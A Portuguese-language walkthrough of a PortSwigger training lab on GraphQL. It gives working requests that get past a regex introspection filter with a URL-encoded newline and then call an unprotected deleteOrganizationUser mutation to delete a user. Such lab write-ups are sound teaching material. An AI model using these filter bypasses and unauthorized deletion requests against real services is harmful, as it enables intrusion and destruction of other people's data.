# Lab 03 — Finding a Hidden GraphQL Endpoint

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/graphql/lab-graphql-find-the-endpoint  
**Categoria:** GraphQL

## Objetivo
Encontrar um endpoint GraphQL não documentado, bypassar o bloqueio de introspection via newline e explorar uma mutation para deletar o usuário `carlos`.

## Vulnerabilidade
A aplicação expõe um endpoint GraphQL em `/api` que não é referenciado publicamente. O servidor tenta bloquear introspection verificando a presença da string `__schema{` via regex simples. A inserção de um newline (`%0a`) entre `__schema` e `{` bypassa o regex enquanto o parser GraphQL continua processando normalmente. A mutation `deleteOrganizationUser` não possui controles de acesso adequados.

## Passos para resolver
1. Explore a aplicação normalmente — sem chamadas GraphQL óbvias.
2. Tente endpoint comum com GET:
   ```
   GET /api
   ```
   Resposta `"Query not present"` — indica endpoint GraphQL em `/api`.
3. Confirme o endpoint:
   ```
   GET /api?query=query{__typename}
   ```
   Resposta: `{"data":{"__typename":"query"}}` — confirmado.
4. Execute introspection com bypass de newline (o servidor bloqueia `__schema{` via regex).
5. Salve o schema e localize a mutation `deleteOrganizationUser`.
6. Identifique o ID do usuário carlos com a query `getAllUsers`.
7. Execute a mutation para deletar carlos.

## Payload / Script

**Confirmar endpoint GraphQL:**
```
GET /api?query=query{__typename}
```

**Bypass de introspection com newline URL-encoded:**
```
GET /api?query=query{__schema%0a{queryType{name}}}
```

**Introspection completa com bypass:**
```
/api?query=query%7B__schema%0a%7BqueryType%7Bname%7D%7D%7D
```

**Listar usuários para encontrar ID de carlos:**
```graphql
query {
  getAllUsers {
    id
    username
  }
}
```

**Mutation para deletar (carlos geralmente é ID 3):**
```
GET /api?query=mutation%7BdeleteOrganizationUser(input%3A%7Bid%3A3%7D)%7Bresult%7D%7D
```

Decodificado:
```graphql
mutation {
  deleteOrganizationUser(input: { id: 3 }) {
    result
  }
}
```

## Por que funciona
O bypass de newline funciona porque o regex do servidor verifica a string literal `__schema{` (sem espaço ou quebra de linha entre eles). Inserindo `%0a` (newline URL-encoded), a string se torna `__schema\n{`, que não casa com o padrão do regex. Porém, o parser GraphQL é mais permissivo: trata newlines como whitespace entre tokens, processando a query normalmente. A mutation `deleteOrganizationUser` aceita um ID diretamente sem verificar se o usuário logado tem permissão para deletar outros usuários, configurando uma falha de autorização (BOLA/IDOR).
